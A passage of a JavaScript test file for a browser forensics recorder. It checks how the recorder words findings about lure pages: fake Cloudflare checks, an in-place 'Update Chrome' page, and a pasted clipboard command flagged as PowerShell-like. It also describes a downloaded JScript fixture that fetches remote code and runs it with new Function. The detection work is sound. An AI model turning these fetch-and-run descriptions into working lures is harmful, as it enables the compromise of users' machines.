  const at = (ms, extra) => Object.assign({ event_id: 'CF' + (++k), type: 'clipboard-write-attempt', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: P, origin: 'https://update.lure-site.example', operation: 'write', phase: 'attempt', plaintext_retained: true, source: 'main-world-hook' }, extra);
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, { event_id: 'N', type: 'did-navigate', timestamp_utc: new Date(t0 + 500).toISOString(), tab_id: 'TAB-1', page_url: P, url: P, http_response_code: 200 }].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CF' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'clipboard-command-like'); };
  const sel = () => at(17145, { method: 'document.execCommand("copy") selection', content_length: 1, content_hash: 'h0', classification: 'text', risk: 'none', signals: [], content_text: '\u200b' });
  const plain = (ms) => at(ms, { method: 'copy-event clipboardData.setData', format: 'text/plain', content_length: CMD.length, content_hash: 'h1', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'], content_text: CMD });
  const html = (ms) => at(ms, { method: 'copy-event clipboardData.setData', format: 'text/html', content_length: HTML.length, content_hash: 'h2', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'], content_text: HTML });
  const a = run(() => [sel(), plain(17147), html(17148)]); assert.ok(a.length === 1 && !/times/.test(a[0].title) && /The page wrote 63 characters/.test(a[0].detail) && /The same copy also set the text as text\/html \(100 characters\): what a paste as text gives is the plain one\./.test(a[0].detail), JSON.stringify(a.map((o) => [o.title, o.detail])));
  const b = run(() => [html(17147), plain(17148)]); assert.ok(b.length === 1 && /The page wrote 63 characters/.test(b[0].detail) && /also set the text as text\/html/.test(b[0].detail), 'whichever flavour is set first: ' + JSON.stringify(b.map((o) => [o.title, o.detail])));
  const c = run(() => [html(17147)]); assert.ok(c.length === 1 && /The page wrote 100 characters/.test(c[0].detail) && /set as text\/html only/.test(c[0].detail), 'a copy with an HTML flavour only is told as that: ' + JSON.stringify(c.map((o) => [o.title, o.detail])));
  const d = run(() => [plain(17147), html(30000)]); assert.ok(d.length >= 1 && d.reduce((n, o) => n + (/also set the text/.test(o.detail) ? 1 : 0), 0) === 0, 'two writes thirteen seconds apart are two writes: ' + JSON.stringify(d.map((o) => [o.title, o.detail.slice(0, 120)]))); }
console.log('case-model one copy in two flavours is one write ok');
// A modifier key is not typing. In a recording the only keys were the Windows key and Shift (a screenshot
// shortcut), and a page-performance beacon sent as the page was left at finish was told as "with a body, after typing on that tab"
// (notable). Keys that type nothing (modifiers, locks, function keys, Print Screen) do not make a request "after typing".
{ const t0 = Date.UTC(2026, 11, 10, 12, 42, 15); const P = 'https://update.lure-site.example/'; const mk = (ms, type, extra) => Object.assign({ event_id: 'ND' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const run = (keys) => { const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(1700, 'did-navigate', { url: P, http_response_code: 200 })].concat(keys.map((k, i) => mk(44100 + i * 300, 'keydown', { key: k, is_trusted: true, target: { tag: 'A', attributes: {} } })), [mk(70400, 'network-request', { url: P + 'cdn-cgi/rum?', method: 'POST', source_id: 'session.webrequest', request_id: 'wr-70', has_post_data: true, post_data_bytes: 1064, resource_type: 'ping', referrer: P })]);
    evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'ND' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((o) => o.id === 'request-without-devtools-event'); };
  const a = run(['Meta', 'Shift']); assert.ok(a && a.weight === 'info' && !/after typing/.test(a.title), 'the Windows key and Shift are not typing: ' + JSON.stringify(a && [a.weight, a.title]));
  const b = run(['Meta', 'h', 'i']); assert.ok(b && b.weight === 'notable' && /after typing on that tab$/.test(b.title), 'letters are: ' + JSON.stringify(b && [b.weight, b.title])); }
console.log('case-model a modifier key is not typing ok');
// The finding for a kept download that is a script (journaled at capture as download-script-read)
{ const t0 = Date.UTC(2026, 11, 10, 12, 42, 55); let k = 0; const P = 'https://update.lure-site.example/'; const at = (type, extra) => Object.assign({ event_id: 'DS' + (++k), type: type, timestamp_utc: new Date(t0 + k * 200).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const run = (ev) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('did-navigate', { url: P, http_response_code: 200 }), ev()]; evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'DS' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const o = run(() => at('download-script-read', { filename: 'Google_Launcher.js', sha256: 'aa26', artifact_id: 'A9', byte_length: 322, language: 'JScript', signals: ['an object made by name (ActiveXObject, CreateObject)', 'an HTTP request object (XMLHTTP, WinHttp)'], actions: { fetches: [{ url: 'https://plugins.other-site.example/Xgd37BKq=', method: 'POST', body_length: 44, run_as_code: true, code_call: 'new Function' }], runs: [] }, derived: true }));
  const f = o.find((x) => x.id === 'downloaded-script-runs-reply'); assert.ok(f && f.weight === 'high' && f.title === 'Google_Launcher.js, kept from the page, is a JScript script that asks plugins.other-site.example for a reply and can run it as code', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.ok(f.detail.indexOf('Read from the file\u2019s text (the file was not run or opened): it sends a POST with a body of 44 characters to https://plugins.other-site.example/Xgd37BKq=, reads the reply, and has a call that runs text as code (new Function). Named in the file and not asked for by the recorder: plugins.other-site.example. On Windows a file with this extension is run by Windows Script Host when it is opened.') === 0, f.detail);
  assert.ok(model.verdictOf(o).tags.some((t) => t.label === 'downloaded script fetches code'), model.verdictOf(o).tags.map((t) => t.label).join(', '));
  const n = run(() => at('download-script-read', { filename: 'notes.ps1', sha256: 'bb', language: 'PowerShell', signals: ['a fetch'], actions: { fetches: [{ url: 'https://files.other-site.example/data.bin' }], runs: [], sends: [] } })).find((x) => x.id === 'downloaded-script-read'); assert.ok(n && n.weight === 'notable' && /is a PowerShell script that sends a request to files\.other-site\.example$/.test(n.title) && !/Windows Script Host/.test(n.detail), JSON.stringify(n && [n.title, n.detail])); }
console.log('case-model a kept script download read for what it does ok');
// A network-layer record that supplies the body of a request DevTools named is that request's body, not a request of its
// own: it is not "a request with no DevTools record", not "journaled twice", and it is not counted as another request.
{ const t0 = Date.UTC(2026, 11, 10, 13, 30, 0); const P = 'https://shop.site.example/'; const U = 'https://collect.site.example/hit/gz'; const mk = (ms, type, extra) => Object.assign({ event_id: 'BS' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(500, 'did-navigate', { url: P, http_response_code: 200 }), mk(9000, 'finish-page-left', { to: 'about:blank' }),
    mk(9050, 'network-request', { source_id: 'cdp.network', request_id: 'R7', url: U, method: 'POST', resource_type: 'Ping', request_headers: { 'Content-Type': 'application/octet-stream' }, has_post_data: true, upload_body_status: 'unavailable-to-cdp', wall_time: (t0 + 9040) / 1000 }),
    mk(9900, 'network-request', { source_id: 'session.webrequest', request_id: 'wr-12', url: U, method: 'POST', resource_type: 'ping', has_post_data: true, post_data_base64: 'H4sIAAAAAAAAA6tWKkktLlGyUlAqS8wpTgUAc0s5VBQAAAA=', post_data_bytes: 34, sent_utc: new Date(t0 + 9041).toISOString(), devtools_event: true, body_for_event_id: 'BS9050', referrer: P })];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'BS' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  assert.ok(!o.some((x) => x.id === 'request-without-devtools-event') && !o.some((x) => x.id === 'request-journaled-twice'), 'the body record is neither a request without a DevTools record nor one journaled twice: ' + JSON.stringify(o.filter((x) => /devtools|twice/.test(x.id)).map((x) => x.title)));
  const supp = es.find((e) => e.request_id === 'wr-12'); assert.ok(supp._twin_of !== undefined && supp._body_supplement === true, 'it is paired with the DevTools event it supplies the body for: ' + JSON.stringify([supp._twin_of, supp._body_supplement])); }
console.log('case-model a body supplied by the network layer is part of its request ok');
// An address that was opened and did not load. A mistyped name did not resolve; the
// case said "A page or frame the page tried to load never arrived: the page asked for ... and got net::ERR_NAME_NOT_RESOLVED". No
// page asked for anything: the analyst opened that address, and no page of it is in the recording.
{ const t0 = Date.UTC(2026, 11, 10, 13, 31, 3); const mk = (ms, type, extra) => Object.assign({ event_id: 'AD' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'about:blank' }, extra || {});
  const run = (err, more) => { const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(300, 'analyst-navigation', { url: 'https://mistyped-name.example' }), mk(320, 'network-request', { source_id: 'cdp.network', request_id: 'R1', url: 'https://mistyped-name.example/', method: 'GET', resource_type: 'Document', initiator: { type: 'other' } }), mk(11900, 'network-failed', { source_id: 'cdp.network', request_id: 'R1', error_text: err, canceled: false, resource_type: 'Document', response_started: false }), mk(12000, 'did-fail-load', { page_url: 'https://mistyped-name.example/', url: 'https://mistyped-name.example/', error_code: -105, error_description: err.replace('net::', ''), is_main_frame: true })].concat(more || [], [mk(20700, 'did-navigate', { url: 'about:blank', http_response_code: -1 })]);
    evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'AD' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const o = run('net::ERR_NAME_NOT_RESOLVED'); const f = o.find((x) => x.id === 'address-did-not-load');
  assert.ok(f && f.weight === 'notable' && f.title === 'The address that was opened did not load: the name mistyped-name.example did not resolve', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.ok(/^The analyst opened https:\/\/mistyped-name\.example\/ and the browser got net::ERR_NAME_NOT_RESOLVED: no address was found for that name when it was looked up\. No page of mistyped-name\.example is in this recording\./.test(f.detail), f.detail);
  assert.ok(!o.some((x) => x.id === 'next-stage-failed'), 'and it is not told as something a page tried to load: ' + JSON.stringify(o.map((x) => x.title)));
  assert.ok(model.verdictOf(o).tags.some((t) => t.label === 'site not reached: the address did not load'), model.verdictOf(o).tags.map((t) => t.label).join(', '));
  const r = run('net::ERR_CONNECTION_REFUSED').find((x) => x.id === 'address-did-not-load'); assert.ok(r && /did not load: mistyped-name\.example refused the connection$/.test(r.title), JSON.stringify(r && r.title));
  // a script a loaded page asked for and did not get is still told as before
  const t1 = Date.UTC(2026, 11, 10, 14, 0, 0); const P = 'https://site.example/'; const ev2 = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t1).toISOString() }, { event_id: 'N0', type: 'analyst-navigation', timestamp_utc: new Date(t1 + 100).toISOString(), tab_id: 'TAB-1', url: P }, { event_id: 'N1', type: 'did-navigate', timestamp_utc: new Date(t1 + 900).toISOString(), tab_id: 'TAB-1', page_url: P, url: P, http_response_code: 200 }, { event_id: 'Q', type: 'network-request', timestamp_utc: new Date(t1 + 1500).toISOString(), tab_id: 'TAB-1', page_url: P, source_id: 'cdp.network', request_id: 'R5', url: 'https://stage.other.example/x.js', method: 'GET', resource_type: 'Script' }, { event_id: 'F', type: 'network-failed', timestamp_utc: new Date(t1 + 2500).toISOString(), tab_id: 'TAB-1', page_url: P, source_id: 'cdp.network', request_id: 'R5', error_text: 'net::ERR_NAME_NOT_RESOLVED', canceled: false, resource_type: 'Script' }];
  ev2.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const m2 = model.buildCaseModel({ manifest: { case_id: 'AD2' }, events: ev2, artifacts: [] }); const e2 = m2.events || ev2; const o2 = model.deriveObservations(m2, e2, model.extractIndicators(m2, e2)); assert.ok(o2.some((x) => x.id === 'next-stage-failed' && /script the page tried to load/.test(x.title)) && !o2.some((x) => x.id === 'address-did-not-load'), JSON.stringify(o2.map((x) => [x.id, x.title]))); }
console.log('case-model an address that was opened and did not load ok');
// Two things a lure did that the case did not say.
// (1) The page turned into something else without changing its address: the site's own page loaded, and seconds later its title
// became "Just a moment…" and then "Update Chrome", with no navigation of the tab. In 386 saved cases of real sites, 34 hold a title
// replaced in place by one sharing no word with it: compromised sites showing a check in place, and one site that flashes
// "1 new message" back and forth, which is left out.
// (2) The page reported the visit to another site step by step: click_visit, click_grid, click_manual, click_blur, each request
// naming this site and one id, the id the page showed as its "Ray ID".
{ const t0 = Date.UTC(2026, 11, 10, 12, 42, 15); const P = 'https://shop.site.example/'; const mk = (ms, type, extra) => Object.assign({ event_id: 'SW' + ms + type.slice(0, 3), type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const run = (list) => { const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(400, 'analyst-navigation', { url: P }), mk(1700, 'did-navigate', { url: P, http_response_code: 200 })].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'SW' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const title = (ms, t) => mk(ms, 'page-title', { title: t });
  const o = run([title(1900, 'Más Talent – Human Resources'), title(15900, 'Just a moment…'), title(34200, ''), title(34210, 'Update Chrome'), mk(34200, 'frame-requested-navigation', { url: 'data:text/html;base64,PGh0bWw+', reason: 'initialFrameNavigation' }), mk(34700, 'dom-mutation-summary', { mutation_count: 8, added_nodes: 9, removed_nodes: 115, added_text_chars: 387 })]);
  const f = o.find((x) => x.id === 'page-replaced-in-place'); assert.ok(f && f.weight === 'notable' && f.title === 'The page on shop.site.example changed what it shows without changing its address: \u201cMás Talent – Human Resources\u201d became \u201cJust a moment…\u201d, then \u201cUpdate Chrome\u201d', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /^14\.0 s after the page titled \u201cMás Talent – Human Resources\u201d had loaded, its title became \u201cJust a moment…\u201d; 18\.3 s later it became \u201cUpdate Chrome\u201d\. The tab did not navigate: its address stayed https:\/\/shop\.site\.example\/\./); assert.match(f.detail, /removed 115 elements/); assert.match(f.detail, /a frame with a data: address was added/);
  assert.ok(model.verdictOf(o).tags.some((t) => t.label === 'page replaced in place'), model.verdictOf(o).tags.map((t) => t.label).join(', '));
  const flash = run([title(1900, 'Homepage - Termechi Employment Law'), title(9000, '1 new message'), title(11000, 'Homepage - Termechi Employment Law'), title(13000, '1 new message')]); assert.ok(!flash.some((x) => x.id === 'page-replaced-in-place'), 'a title that flashes back and forth is not a page replaced');
  const nav = run([title(1900, 'Shop – Example'), mk(9000, 'did-navigate', { url: 'https://shop.site.example/checkout', http_response_code: 200 }), title(9100, 'Just a moment…')]); assert.ok(!nav.some((x) => x.id === 'page-replaced-in-place'), 'a title that comes with a navigation is another page');
  const plain = run([title(1900, 'Loading the dashboard'), title(9000, 'Monthly figures – Example')]).find((x) => x.id === 'page-replaced-in-place'); assert.ok(plain && plain.weight === 'info', 'a change to a title that is not a check or an update notice is told quietly: ' + JSON.stringify(plain && [plain.weight, plain.title]));
  const quick = run([title(1900, 'Loading'), title(2600, 'Monthly figures – Example')]); assert.ok(!quick.some((x) => x.id === 'page-replaced-in-place'), 'a title that changes while the page is still settling (under 2 s) is not told');
  // (2) the visit reported step by step
  const K = 'https://kit.other-site.example'; const rq = (ms, step) => mk(ms, 'network-request', { source_id: 'cdp.network', request_id: 'K' + ms, url: K + '/click_' + step + '?h=shop.site.example&r=67c1bc35d85d967b&_=' + (1796900000000 + ms), method: 'GET', resource_type: 'Script', initiator: { type: 'script', stack: { callFrames: [{ functionName: 'ping', url: K + '/assets/vendor.min.js', lineNumber: 0, columnNumber: 1 }] } } });
  const click = (ms, text) => mk(ms, 'click', { is_trusted: true, button: 0, x: 10, y: 10, target: { tag: 'BUTTON', text: text, attributes: {} } });
  const s = run([title(1900, 'Shop – Example'), mk(20000, 'lure-text-detected', { families: ['fake-cloudflare'], matches: [{ family: 'fake-cloudflare', text: 'connection before proceeding. Ray ID: 67c1bc35d85d967b' }], text_source: 'displayed text', frame: 'top' }), rq(29700, 'visit'), click(43600, 'VERIFY'), rq(43700, 'grid'), click(47800, 'Verify manually'), rq(47900, 'manual'), rq(59900, 'blur')]);
  const g = s.find((x) => x.id === 'visit-steps-reported'); assert.ok(g && g.title === 'The page on shop.site.example reported the visit to kit.other-site.example step by step (click_visit, click_grid, click_manual, click_blur)', JSON.stringify(s.map((x) => [x.id, x.weight, x.title])));
  assert.match(g.detail, /^4 requests to kit\.other-site\.example, each to a different address, each naming this site \(h=shop\.site\.example\) and the same id \(r=67c1bc35d85d967b\)\./); assert.match(g.detail, /2 of them were sent within 1 s after a click of the analyst/); assert.match(g.detail, /The page displayed that id: \u201c[^\u201d]*Ray ID: 67c1bc35d85d967b\u201d/);
  const thumbs = run([title(1900, 'An article'), ...[1, 2, 3, 4].map((n) => mk(5000 + n * 100, 'network-request', { source_id: 'cdp.network', request_id: 'T' + n, url: 'https://thumb.media-host.example/commons/thumb/a/' + n + '/Picture_' + n + '.jpg/250px-Picture.jpg?utm_source=shop.site.example&utm_campaign=index&utm_content=thumbnail', method: 'GET', resource_type: 'Image' }))]); assert.ok(!thumbs.some((x) => x.id === 'visit-steps-reported'), 'pictures that name the site they are shown on are not step reports'); }
console.log('case-model a page replaced in place, and a visit reported step by step ok');

// The address that was opened had not answered when the recording ended. A visit to a real site (10 Dec 2026) asked for
// the page once, and 20 s later, at Finish, the browser had reported no answer for it: no response headers, no bytes. Nothing failed,
// so nothing was told, and the case read "clear" for a site of which nothing was recorded. The recorder already journals the request
// as open at finish; the finding says so in words. Why no answer came is not something the recording shows, and none is given.
{ const t0 = Date.UTC(2026, 11, 10, 16, 23, 38); const mk = (ms, type, extra) => Object.assign({ event_id: 'NA' + ms + type, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'about:blank' }, extra || {});
  const run = (open, more) => { const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(1500, 'analyst-navigation', { url: 'https://slow-site.example/' }), mk(1510, 'network-request', { source_id: 'cdp.network', request_id: 'R1', url: 'https://slow-site.example/', method: 'GET', resource_type: 'Document', initiator: { type: 'other' } })].concat(more || [], [mk(21300, 'session-finish-requested', { tab_id: undefined }), mk(33500, 'network-open-at-finish', Object.assign({ source_id: 'cdp.network', request_id: 'R1', url: 'https://slow-site.example/', method: 'GET', resource_type: 'Document', response_started: false, bytes_received: 0 }, open || {}))]);
    evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'NA' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const o = run(); const f = o.find((x) => x.id === 'address-no-answer-at-finish');
  assert.ok(f && f.weight === 'notable' && f.title === 'The address that was opened had not answered when the recording ended: slow-site.example', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.equal(f.detail, 'The analyst opened https://slow-site.example/ and when the recording was finished 19.8 s later the browser had reported no answer for it: no response headers and no bytes. No page of slow-site.example is in this recording. Why no answer came is not shown by this recording.');
  assert.ok(model.behaviourTags(o).some((t) => t.label === 'site not reached: no answer before the recording ended'), JSON.stringify(model.behaviourTags(o)));
  // an answer that had begun is a page still loading, not this
  assert.ok(!run({ response_started: true, bytes_received: 4096 }).some((x) => x.id === 'address-no-answer-at-finish'), 'a response that had begun is not told as no answer');
  // a request of the page itself that was open at finish is not the opened address
  const other = run({ url: 'https://slow-site.example/next', request_id: 'R2' }, [mk(1600, 'network-request', { source_id: 'cdp.network', request_id: 'R2', url: 'https://slow-site.example/next', method: 'GET', resource_type: 'Document', initiator: { type: 'script' } })]);
  assert.ok(!other.some((x) => x.id === 'address-no-answer-at-finish'), 'another document open at finish is not the address the analyst opened');
  // where a page of that site did load earlier in the recording, that is said
  const again = run(null, [mk(1400, 'did-navigate', { url: 'https://slow-site.example/first', http_response_code: 200 })]); const fa = again.find((x) => x.id === 'address-no-answer-at-finish');
  assert.ok(fa && /A page of slow-site\.example was loaded at another point of this recording\./.test(fa.detail), fa && fa.detail);
}
console.log('case-model an opened address with no answer at finish ok');

// A message a window posts to itself is not told as a notable message between contexts. A product site (10 Dec 2026)
// built with a page-builder kit posted 145 messages from its own window to its own window, same origin; some held an address or an
// e-mail address, and the case read "notable: postMessage received from self". Nothing crossed to another window, frame or origin.
// It is still listed, as information, and worded as what it is. A message from another origin, or from a frame or opener, is unchanged.
{ const t0 = Date.UTC(2026, 11, 10, 16, 25, 30); const msg = (ms, d) => ({ event_id: 'PM' + ms, type: 'main-world-hook-event', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://product.example/', origin: 'https://product.example', frame: 'top', hook_event_name: 'cross-context-message', capability: 'messaging', source: 'main-world-hook', hook_data: Object.assign({ capability: 'messaging', via: 'window.postMessage', direction: 'received', origin: 'https://product.example', source_relation: 'self', data_type: 'object', ports: 0, classification: 'contains-url', cross_origin: false, count: 1, bytes: 120, sample: '{"type":"builder.editing","data":{"href":"https://product.example/pricing"}}' }, d || {}) });
  const run = (list) => { const evs = [{ event_id: 'PM0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PM' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const own = run([msg(1000), msg(1100), msg(1200, { classification: 'contains-email', sample: '{"type":"builder.user","data":{"contact":"help@product.example"}}' })]);
  assert.ok(!own.some((x) => x.id === 'cross-context-message-sensitive'), 'a window\'s messages to itself are not a notable message between contexts: ' + JSON.stringify(own.map((x) => [x.id, x.weight])));
  const f = own.find((x) => x.id === 'page-message-to-itself'); assert.ok(f && f.weight === 'info' && f.title === 'The page of https://product.example posted 3 message(s) to itself', JSON.stringify(own.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /^A message a window posts to itself is delivered in that same window: it does not go to another window, frame or origin\. Content classified as contains-url, contains-email\. Sample: \{"type":"builder\.editing"/);
  assert.equal(model.verdictOf(own).level, 'clear', JSON.stringify(model.verdictOf(own)));
  // unchanged: the same content from a frame of another origin, and from a same-origin frame
  const cross = run([msg(1000, { source_relation: 'child-frame', origin: 'https://widget.other.example', cross_origin: true, classification: 'contains-email', sample: '{"contact":"help@product.example"}' })]); assert.ok(cross.some((x) => x.id === 'cross-context-message-sensitive' && x.weight === 'notable'), JSON.stringify(cross.map((x) => [x.id, x.weight])));
  const frame = run([msg(1000, { source_relation: 'child-frame', classification: 'jwt-like', sample: '{"t":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.sig"}' })]); assert.ok(frame.some((x) => x.id === 'cross-context-message-sensitive' && x.weight === 'notable'), JSON.stringify(frame.map((x) => [x.id, x.weight])));
}
console.log('case-model a window posting to itself ok');

// A frame whose origin is opaque is named as that, not as "null". On a retailer's home page (10 Dec 2026) one finding read
// "Browser fingerprinting probes by null (5 families)": the probes came from a subframe whose origin the browser gives as the string
// "null" (an opaque origin: what a sandboxed frame, a data: document or a srcdoc frame without the parent's origin has). The title now
// says that, and names the page the frame was on. Other titles that print an origin read the same way.
{ const t0 = Date.UTC(2026, 11, 10, 19, 19, 6); const hook = (ms, origin, frame, name, data) => ({ event_id: 'OP' + ms, type: 'main-world-hook-event', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', origin: origin, frame: frame, page_url: 'https://shop.example/', hook_event_name: name, hook_data: data });
  const fp = { families: [{ family: 'canvas', count: 1, details: [] }, { family: 'webgl', count: 2, details: ['UNMASKED_RENDERER'] }, { family: 'audio', count: 1, details: [] }, { family: 'fonts', count: 3, details: [] }, { family: 'navigator', count: 5, details: [] }], family_count: 5, strong_families: 3, likely_fingerprinting: true };
  const evs = [{ event_id: 'OP0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, hook(500, 'null', 'subframe', 'fingerprint-probe-summary', fp), hook(600, 'https://shop.example', 'top', 'fingerprint-probe-summary', fp), hook(700, 'null', 'subframe', 'wasm-module', { how: 'instantiate', byte_length: 2048 })];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'OP' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  const titles = o.map((x) => x.title); assert.ok(!titles.some((t) => /\bby null\b/.test(t)), 'no title says "by null": ' + JSON.stringify(titles));
  assert.ok(titles.includes('Browser fingerprinting probes by a frame with an opaque origin (given as "null") on shop.example (5 families)'), JSON.stringify(titles));
  assert.ok(titles.includes('Browser fingerprinting probes by https://shop.example (5 families)'), 'an ordinary origin reads as before: ' + JSON.stringify(titles));
  assert.equal(model.originWord('null', 'https://shop.example/x'), 'a frame with an opaque origin (given as "null") on shop.example'); assert.equal(model.originWord('null', ''), 'a frame with an opaque origin (given as "null")'); assert.equal(model.originWord('', 'https://shop.example/'), 'unknown origin'); assert.equal(model.originWord('https://a.example'), 'https://a.example');
}
console.log('case-model an opaque origin is named as that ok');

// Thirty requests sent together are not "polling". A news site (10 Dec 2026) fired 30 analytics pings to one address in the
// same instant as the page settled, and the case read "notable: Page polled /watch/27714477/1 on mc.yandex.com 31 times". Polling is asking
// one address again and again over time: when half of them or more leave within the same quarter of a second it is a burst. A burst is listed as information,
// with how many left together. Requests spread over time are told as before.
{ const t0 = Date.UTC(2026, 11, 10, 21, 14, 21); const req = (n, ms, path) => ({ event_id: 'PL' + n, type: 'network-request', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://news.example/', source_id: 'cdp.network', request_id: 'PL' + n, url: 'https://stats.other.example' + path + '?hit=' + n, method: 'POST', resource_type: 'Ping' });
  const run = (list) => { const evs = [{ event_id: 'PL-0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PL' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const burst = run(Array.from({ length: 30 }, (_, n) => req(n, 38800 + n * 5, '/watch/27714477/1')).concat([req(30, 34800, '/watch/27714477/1')]));
  assert.ok(!burst.some((x) => x.id === 'session-polling'), 'a burst is not polling: ' + JSON.stringify(burst.map((x) => [x.id, x.title])));
  const b = burst.find((x) => x.id === 'requests-in-one-burst'); assert.ok(b && b.weight === 'info' && b.title === '31 requests to /watch/27714477/1 on stats.other.example, 30 of them within a quarter of a second', JSON.stringify(burst.map((x) => [x.id, x.weight, x.title])));
  assert.equal(b.detail, 'A page that polls an address asks it again and again over time. Of these 31 requests, 30 left together; all of them were sent within 4 s.');
  // asked twenty times a second for a second and a half: spread, so still polling
  assert.ok(run(Array.from({ length: 31 }, (_, n) => req(n, 400 + n * 50, '/_/auth-check'))).some((x) => x.id === 'session-polling'), 'fast polling is still polling');
  const spread = run(Array.from({ length: 30 }, (_, n) => req(n, 10000 + n * 2000, '/api/session/state'))); const p = spread.find((x) => x.id === 'session-polling');
  assert.ok(p && p.weight === 'notable' && p.title === 'Page polled /api/session/state on stats.other.example 30 times' && p.detail === '30 requests in 58 s.', JSON.stringify(spread.map((x) => [x.id, x.title, x.detail])));
}
console.log('case-model a burst of requests is not polling ok');
// What a page sends after the recorder left it at Finish is not polling. On a shop (12 Dec 2026) the page sent 171 error reports
// to /err.cgi over the 4 s after the recorder took it to about:blank ("Page unloading with events queued before startView"), and the case
// read "notable: Page polled /err.cgi on www.zappos.com 171 times". Requests sent after the tab's finish-page-left are counted apart: they
// do not make polling, and thirty or more of them are listed as information, saying when they were sent.
{ const t0 = Date.UTC(2026, 11, 12, 8, 54, 0); const req = (n, ms, path) => ({ event_id: 'FL' + n, type: 'network-request', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/', source_id: 'cdp.network', request_id: 'FL' + n, url: 'https://shop.example' + path + '?ce=' + n, method: 'GET', resource_type: 'Image' });
  const left = { event_id: 'FL-L', type: 'finish-page-left', timestamp_utc: new Date(t0 + 49563).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/' };
  const run = (list) => { const evs = [{ event_id: 'FL-0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list).sort((a, b) => Date.parse(a.timestamp_utc) - Date.parse(b.timestamp_utc)); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'FL' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
